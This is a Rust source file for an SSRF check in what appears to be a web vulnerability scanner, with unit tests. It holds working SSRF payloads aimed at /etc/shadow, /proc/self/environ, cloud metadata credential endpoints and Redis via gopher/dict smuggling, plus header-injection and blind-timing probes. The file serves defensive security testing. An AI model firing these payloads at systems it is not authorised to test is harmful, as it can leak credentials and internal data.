use async_trait::async_trait;
use regex::Regex;
use reqwest::Client;

use crate::core::scanner::checks::base::targets::extract_all_params;
use crate::core::scanner::checks::VulnerabilityCheck;
use crate::core::scanner::findings::{Confidence, Evidence, Finding, Severity, VulnerabilityType};
use crate::core::scanner::ooast::OoastManager;
use crate::shared::error::BurpResult;

pub struct SsrfCheck;

/// Common SSRF payloads - these are URLs that might trigger internal requests
pub const SSRF_PAYLOADS: &[&str] = &[
    // File protocol (LFI via SSRF) — strongest signal AND fastest (no network call),
    // so these run first before slower internal-IP probes can hit the check timeout
    "file:///etc/passwd",
    "file:///etc/shadow",
    "file:///etc/hosts",
    "file:///var/www/html",
    "file:///proc/self/environ",
    // Localhost and loopback
    "http://localhost",
    "http://127.0.0.1",
    "http://0.0.0.0",
    "http://0",
    "http://127.1",
    "http://127.0.1.1",
    "http://127.0.0.0.1",
    "http://0177.0.0.1",
    "http://2130706433", // 127.0.0.1 in octal
    "http://0x7f000001", // 127.0.0.1 in hex
    // Internal IP ranges
    "http://192.168.1.1",
    "http://10.0.0.1",
    "http://172.16.0.1",
    "http://169.254.169.254", // AWS metadata
    "http://169.254.170.2",   // AWS ECS
    // Common internal services
    "http://internal",
    "http://intranet",
    "http://admin",
    "http://api-internal",
    "http://dev",
    "http://staging",
    "http://test",
    // Cloud metadata endpoints
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200", // Alibaba Cloud
    "http://10.0.0.1:53",     // DNS
    "http://10.0.0.1:22",     // SSH
    // Common ports
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:5432",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
    "http://127.0.0.1:8080",
    // URL encoded
    "http://%6c%6f%63%61%6c%68%6f%73%74", // localhost
    "http://%31%32%37%2e%30%2e%30%2e%31", // 127.0.0.1
    // Protocol smuggling
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:6379/info",
];

/// Parameters that might be vulnerable to SSRF
pub const SSRF_PARAMS: &[&str] = &[
    "url",
    "link",
    "uri",
    "path",
    "next",
    "redirect",
    "redirect_url",
    "redirect_uri",
    "return",
    "return_url",
    "callback",
    "callback_url",
    "webhook",
    "webhook_url",
    "endpoint",
    "server",
    "host",
    "proxy",
    "proxy_url",
    "fetch",
    "fetch_url",
    "load",
    "load_url",
    "source",
    "source_url",
    "data",
    "data_url",
    "image",
    "image_url",
    "avatar",
    "avatar_url",
    "file",
    "file_url",
    "document",
    "document_url",
];

/// Headers that might be vulnerable to SSRF via header injection
pub const SSRF_HEADERS: &[&str] = &[
    "X-Forwarded-For",
    "X-Forwarded-Host",
    "X-Forwarded-Server",
    "X-Real-IP",
    "Host",
    "Referer",
    "Origin",
    "From",
];

/// Indicators that an SSRF was truly successful.
///
/// IMPORTANT: these must be CONTENT markers that only appear when the server
/// actually retrieved an internal resource — NOT words that appear inside the
/// SSRF payload itself (e.g. "localhost", "127.0.0.1", "internal"). If a
/// payload is simply reflected/echoed by the server, its own substrings would
/// match those words and produce false positives.
pub const SSRF_SUCCESS_INDICATORS: &[&str] = &[
    // Local file content leaked via file://
    "root:x:0:0",
    "daemon:x:1:1",
    "www-data:x:",
    // Cloud metadata content (AWS / GCP / Azure)
    "instance-id",
    "ami-id",
    "instance_type",
    "security-credentials",
    "computemetadata",
    "local-ipv4",
    // Internal service content markers
    "redis_version",
    "mysql_native_password",
    "server version",
    "[mysqld]",
];

#[async_trait]
impl VulnerabilityCheck for SsrfCheck {
    fn name(&self) -> &str {
        "ssrf"
    }

    fn description(&self) -> &str {
        "Detects Server-Side Request Forgery vulnerabilities"
    }

    fn vulnerability_types(&self) -> Vec<VulnerabilityType> {
        vec![VulnerabilityType::SensitiveDataExposure]
    }

    fn needs_params(&self) -> bool {
        true
    }

    async fn check_with_params(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Baseline response (original URL, no SSRF payload)
        let baseline = match client.get(url).send().await {
            Ok(resp) => resp.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };
        let baseline_lower = baseline.to_lowercase();

        // Test each parameter with SSRF payloads
        for param in params {
            for payload in SSRF_PAYLOADS {
                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, payload) {
                    Some(u) => u,
                    None => continue,
                };

                // Try to detect SSRF by checking if the response contains internal data
                let response = client.get(&test_url).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();
                    let body_lower = body.to_lowercase();

                    // Response must differ from baseline
                    let len_diff = (body.len() as f64 - baseline.len() as f64).abs();
                    let baseline_threshold = baseline.len() as f64 * 0.2;
                    let body_significantly_changed = len_diff > baseline_threshold && len_diff > 50.0;

                    // New internal data NOT present in baseline
                    let new_internal_data = SSRF_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| {
                            let key = indicator.to_lowercase();
                            body_lower.contains(&key) && !baseline_lower.contains(&key)
                        });

                    // New sensitive file content (root:x:, etc.) — very strong
                    let has_file_leak = ["root:x:0:0", "daemon:x:1:1", "www-data:x:"].iter()
                        .any(|f| body_lower.contains(f) && !baseline_lower.contains(f));

                    // Flag only with strong evidence: the response must expose
                    // NEW internal content that was not present in the baseline.
                    // Payload reflection alone is NOT evidence of SSRF.
                    let should_flag = has_file_leak
                        || (body_significantly_changed && new_internal_data);

                    if should_flag {
                        let mut confidence = Confidence::Firm;
                        let mut severity = Severity::High;

                        // Increase confidence if we see file contents
                        if has_file_leak {
                            confidence = Confidence::Certain;
                            severity = Severity::Critical;
                        }

                        findings.push(
                            Finding::new(
                                VulnerabilityType::SensitiveDataExposure,
                                severity,
                                confidence,
                                format!("SSRF vulnerability in parameter '{}'", param),
                                url.to_string(),
                                Evidence {
                                    request: format!("GET {}?{}={}", url, param, payload),
                                    response: "Internal data exposed via SSRF".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "The parameter '{}' appears to be vulnerable to Server-Side Request Forgery. \
                                 The server may be making requests to internal resources based on user input. \
                                 Payload used: {}",
                                param, payload
                            ))
                            .with_remediation(
                                "Validate and sanitize all user-supplied URLs and hosts. \
                                 Use allowlists for permitted domains and IP ranges. \
                                 Block private/internal IP addresses (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.0/8). \
                                 Disable unused URL schemes (file://, ftp://, gopher://, etc.). \
                                 Use network-level controls to prevent internal requests.",
                            )
                            .with_cwe("CWE-918")
                            .with_cvss(9.8),
                        );
                        // Only report once per parameter
                        break;
                    }
                }
            }
        }

        // Test for SSRF via headers
        findings.extend(self.check_header_ssrf(url, client).await?);

        // Test for blind SSRF (time-based)
        findings.extend(self.check_blind_ssrf(url, params, client).await?);

        Ok(findings)
    }

    async fn check_with_target(
        &self,
        target: &crate::core::scanner::crawler::ScanTarget,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let params = if params.is_empty() {
            url::Url::parse(&target.url)
                .map(|u| u.query_pairs().map(|(k, _)| k.to_string()).collect())
                .unwrap_or_default()
        } else {
            params.to_vec()
        };
        self.check_with_params(&target.url, &params, client).await
    }

    async fn check(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let params = extract_all_params(url, None);
        self.check_with_params(url, &params, client).await
    }

    async fn check_ooast(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
        ooast: &dyn OoastManager,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        let oast_payloads: &[(&str, &str)] = &[
            ("{OOAST_URL}", "OOAST HTTP callback"),
            ("{OOAST_URL}/callback", "OOAST callback with path"),
            ("{OOAST_URL}:443", "OOAST HTTPS callback"),
        ];

        for param in params {
            for (payload_template, desc) in oast_payloads {
                let token = ooast.generate_subdomain();
                let oast_url = ooast.build_url(&token, "");

                let payload = payload_template.replace("{OOAST_URL}", &oast_url);
                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, &payload) {
                    Some(u) => u,
                    None => continue,
                };

                let _ = client.get(&test_url).send().await;

                // Wait for callback
                let callback = ooast
                    .wait_for_callback(&token, std::time::Duration::from_secs(5))
                    .await;

                if let Some(cb) = callback {
                    findings.push(
                        Finding::new(
                            VulnerabilityType::SensitiveDataExposure,
                            Severity::Critical,
                            Confidence::Certain,
                            format!("SSRF confirmed via OOAST in parameter '{}'", param),
                            url.to_string(),
                            Evidence {
                                request: format!("GET {}?{}={}", url, param, payload),
                                response: format!(
                                    "OOAST callback received from {} (protocol: {})",
                                    cb.remote_ip, cb.protocol
                                ),
                                response_snippet: cb.request_data.map(|r| {
                                    format!("{} {} from {}", r.method, r.path, r.source_ip)
                                }),
                                payload: Some(payload),
                                highlighting: None,
                            },
                        )
                        .with_description(&format!(
                            "The parameter '{}' is confirmed vulnerable to SSRF via out-of-band \
                             verification. The server made a request to our OOAST endpoint ({}, {}). \
                             {}",
                            param, oast_url, desc, desc
                        ))
                        .with_remediation(
                            "Validate and sanitize all user-supplied URLs. \
                             Block requests to internal/private IP ranges. \
                             Use network-level egress controls.",
                        )
                        .with_cwe("CWE-918")
                        .with_cvss(10.0),
                    );
                    break;
                }
            }
        }

        Ok(findings)
    }
}

impl SsrfCheck {
    /// Check for SSRF via HTTP headers.
    ///
    /// Uses baseline comparison: the response with the SSRF header must differ
    /// significantly from the response without it, AND expose new internal data
    /// that was not present in the baseline. This prevents false positives from
    /// pages that merely contain generic words like "secret" or "token".
    async fn check_header_ssrf(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Baseline: response WITHOUT any SSRF header
        let baseline = match client.get(url).send().await {
            Ok(resp) => resp.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };
        let baseline_lower = baseline.to_lowercase();

        for header_name in SSRF_HEADERS {
            for payload in SSRF_PAYLOADS {
                let mut headers = reqwest::header::HeaderMap::new();
                headers.insert(
                    reqwest::header::HeaderName::from_bytes(header_name.as_bytes()).unwrap(),
                    reqwest::header::HeaderValue::from_str(payload).unwrap(),
                );

                let response = client.get(url).headers(headers).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();
                    let body_lower = body.to_lowercase();

                    // Must differ meaningfully from baseline
                    let len_diff = (body.len() as f64 - baseline.len() as f64).abs();
                    let baseline_threshold = baseline.len() as f64 * 0.2;
                    let body_significantly_changed = len_diff > baseline_threshold && len_diff > 50.0;

                    // New internal data that was NOT in the baseline
                    let new_internal_data = SSRF_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| {
                            let key = indicator.to_lowercase();
                            body_lower.contains(&key) && !baseline_lower.contains(&key)
                        });

                    if body_significantly_changed && new_internal_data {
                        findings.push(
                            Finding::new(
                                VulnerabilityType::SensitiveDataExposure,
                                Severity::Critical,
                                Confidence::Firm,
                                format!("SSRF via header '{}'", header_name),
                                url.to_string(),
                                Evidence {
                                    request: format!("GET {} with header {}: {}", url, header_name, payload),
                                    response: "Internal data exposed via header injection".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "The header '{}' is vulnerable to SSRF. Setting it to '{}' caused the response to \
                                 change significantly and expose internal data not present in the baseline response.",
                                header_name, payload
                            ))
                            .with_remediation(
                                "Never trust HTTP headers for making internal requests. \
                                 Validate and sanitize all header values. \
                                 Use allowlists for permitted values.",
                            )
                            .with_cwe("CWE-918")
                            .with_cvss(9.8),
                        );
                        break;
                    }
                }
            }
        }

        Ok(findings)
    }

    /// Check for blind SSRF (time-based detection)
    async fn check_blind_ssrf(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Baseline timing (original URL, no SSRF payload)
        let baseline_start = std::time::Instant::now();
        let _baseline = client.get(url).send().await;
        let baseline_elapsed = baseline_start.elapsed();

        // Use a payload that would cause a significant delay if SSRF is successful
        // (e.g., pointing to a non-routable internal IP that times out)
        let blind_payloads = &[
            "http://192.168.1.1:1", // Non-routable, will timeout
            "http://10.0.0.1:1",
            "http://172.16.0.1:1",
            "http://127.0.0.1:9999", // Unlikely to have a service
        ];

        for param in params {
            for payload in blind_payloads {
                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, payload) {
                    Some(u) => u,
                    None => continue,
                };

                let start = std::time::Instant::now();
                let _response = client.get(&test_url).send().await;
                let elapsed = start.elapsed();

                // Flag only if the request is significantly slower than the baseline
                // (at least 2x slower AND at least 3 seconds slower)
                let baseline_ms = baseline_elapsed.as_millis() as f64;
                let elapsed_ms = elapsed.as_millis() as f64;
                let significantly_slower =
                    elapsed_ms > baseline_ms * 2.0 + 3000.0 && elapsed_ms >= 5000.0;

                if significantly_slower {
                    findings.push(
                        Finding::new(
                            VulnerabilityType::SensitiveDataExposure,
                            Severity::High,
                            Confidence::Tentative,
                            format!("Blind SSRF vulnerability in parameter '{}'", param),
                            url.to_string(),
                            Evidence {
                                request: format!("GET {}?{}={}", url, param, payload),
                                response: format!("Request took {}ms vs baseline {}ms (possible internal request timeout)", elapsed.as_millis(), baseline_elapsed.as_millis()),
                                response_snippet: None,
                                payload: Some(payload.to_string()),
                                highlighting: None,
                            },
                        )
                        .with_description(&format!(
                            "The parameter '{}' may be vulnerable to blind SSRF. \
                             A request to '{}' took {}ms while a normal request took {}ms, \
                             suggesting the server is making an internal request that's timing out.",
                            param, payload, elapsed.as_millis(), baseline_elapsed.as_millis()
                        ))
                        .with_remediation(
                            "Monitor for unusually long response times that might indicate SSRF attempts. \
                             Implement timeouts on internal requests. \
                             Log and alert on requests to internal IPs.",
                        )
                        .with_cwe("CWE-918")
                        .with_cvss(8.6),
                    );
                    break;
                }
            }
        }

        Ok(findings)
    }
}

/// Extract URLs from JavaScript code that might be vulnerable to SSRF
pub fn extract_ssrf_candidates_from_js(js_code: &str, base_url: &str) -> Vec<String> {
    let mut candidates = Vec::new();

    // Look for fetch, XMLHttpRequest, axios, etc.
    let fetch_regex = Regex::new(r#"fetch\(['"]([^'"]+)['"]"#).unwrap();
    let axios_regex = Regex::new(r#"axios\.\w+\s*\(\s*['"]([^'"]+)['"]"#).unwrap();
    let xhr_regex = Regex::new(r#"XMLHttpRequest.*open\s*\(\s*['"]([^'"]+)['"]"#).unwrap();
    let url_regex = Regex::new(r#"url\s*[:=]\s*['"]([^'"]+)['"]"#).unwrap();

    for cap in fetch_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in axios_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in xhr_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in url_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }

    // Resolve relative URLs
    candidates
        .into_iter()
        .map(|url| {
            if url.starts_with("http") {
                url
            } else {
                format!(
                    "{}/{}",
                    base_url.trim_end_matches('/'),
                    url.trim_start_matches('/')
                )
            }
        })
        .collect()
}

/// Check if a URL is an internal/private IP
pub fn is_internal_ip(host: &str) -> bool {
    // Check for localhost variants
    let host_lower = host.to_lowercase();
    if host_lower == "localhost"
        || host_lower == "127.0.0.1"
        || host_lower == "0.0.0.0"
        || host_lower == "::1"
        || host_lower == "0"
    {
        return true;
    }

    // Check for private IP ranges
    if let Ok(ip) = host.parse::<std::net::IpAddr>() {
        match ip {
            std::net::IpAddr::V4(ipv4) => {
                let octets = ipv4.octets();
                // 10.0.0.0/8
                if octets[0] == 10 {
                    return true;
                }
                // 172.16.0.0/12
                if octets[0] == 172 && octets[1] >= 16 && octets[1] <= 31 {
                    return true;
                }
                // 192.168.0.0/16
                if octets[0] == 192 && octets[1] == 168 {
                    return true;
                }
                // 127.0.0.0/8
                if octets[0] == 127 {
                    return true;
                }
                // 169.254.0.0/16 (link-local)
                if octets[0] == 169 && octets[1] == 254 {
                    return true;
                }
            }
            std::net::IpAddr::V6(_) => {
                // IPv6 private ranges are more complex, skip for now
            }
        }
    }

    // Check for internal hostnames
    let internal_hostnames = &[
        "internal",
        "intranet",
        "local",
        "admin",
        "dev",
        "test",
        "staging",
        "api-internal",
    ];

    for hostname in internal_hostnames {
        if host_lower.contains(hostname) {
            return true;
        }
    }

    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ssrf_check_name_and_description() {
        let check = SsrfCheck;
        assert_eq!(check.name(), "ssrf");
        assert!(!check.description().is_empty());
    }

    #[test]
    fn ssrf_check_vulnerability_types() {
        let check = SsrfCheck;
        let types = check.vulnerability_types();
        assert_eq!(types.len(), 1);
        assert!(types.contains(&VulnerabilityType::SensitiveDataExposure));
    }

    #[test]
    fn ssrf_check_needs_params() {
        let check = SsrfCheck;
        assert!(check.needs_params());
    }

    #[test]
    fn is_internal_ip_localhost() {
        assert!(is_internal_ip("localhost"));
        assert!(is_internal_ip("127.0.0.1"));
        assert!(is_internal_ip("0.0.0.0"));
    }

    #[test]
    fn is_internal_ip_private_ranges() {
        assert!(is_internal_ip("10.0.0.1"));
        assert!(is_internal_ip("10.255.255.255"));
        assert!(is_internal_ip("172.16.0.1"));
        assert!(is_internal_ip("172.31.255.255"));
        assert!(is_internal_ip("192.168.0.1"));
        assert!(is_internal_ip("192.168.255.255"));
        assert!(is_internal_ip("169.254.0.1"));
    }

    #[test]
    fn is_internal_ip_not_internal() {
        assert!(!is_internal_ip("8.8.8.8"));
        assert!(!is_internal_ip("google.com"));
        assert!(!is_internal_ip("192.167.0.1"));
    }

    #[test]
    fn is_internal_ip_internal_hostnames() {
        assert!(is_internal_ip("internal.company.com"));
        assert!(is_internal_ip("admin.local"));
        assert!(is_internal_ip("dev-staging.internal"));
    }

    #[test]
    fn extract_ssrf_candidates_from_js_fetch() {
        let js = r#"
            fetch('/api/data');
            fetch("http://example.com/api");
        "#;
        let candidates = extract_ssrf_candidates_from_js(js, "http://test.com");
        assert_eq!(candidates.len(), 2);
        assert!(candidates.contains(&"http://test.com/api/data".to_string()));
        assert!(candidates.contains(&"http://example.com/api".to_string()));
    }

    #[test]
    fn extract_ssrf_candidates_from_js_axios() {
        let js = r#"axios.get('/api/users');"#;
        let candidates = extract_ssrf_candidates_from_js(js, "http://test.com");
        assert_eq!(candidates.len(), 1);
        assert_eq!(candidates[0], "http://test.com/api/users");
    }

    #[test]
    fn ssrf_payloads_include_common_targets() {
        assert!(SSRF_PAYLOADS.contains(&"http://localhost"));
        assert!(SSRF_PAYLOADS.contains(&"http://127.0.0.1"));
        assert!(SSRF_PAYLOADS.contains(&"http://169.254.169.254"));
        assert!(SSRF_PAYLOADS.contains(&"file:///etc/passwd"));
    }

    #[test]
    fn ssrf_params_include_common_names() {
        assert!(SSRF_PARAMS.contains(&"url"));
        assert!(SSRF_PARAMS.contains(&"redirect"));
        assert!(SSRF_PARAMS.contains(&"callback"));
        assert!(SSRF_PARAMS.contains(&"webhook"));
    }

    #[test]
    fn ssrf_payloads_include_gopher() {
        assert!(SSRF_PAYLOADS.iter().any(|p| p.starts_with("gopher://")));
    }

    #[test]
    fn ssrf_payloads_include_dict() {
        assert!(SSRF_PAYLOADS.iter().any(|p| p.starts_with("dict://")));
    }
}
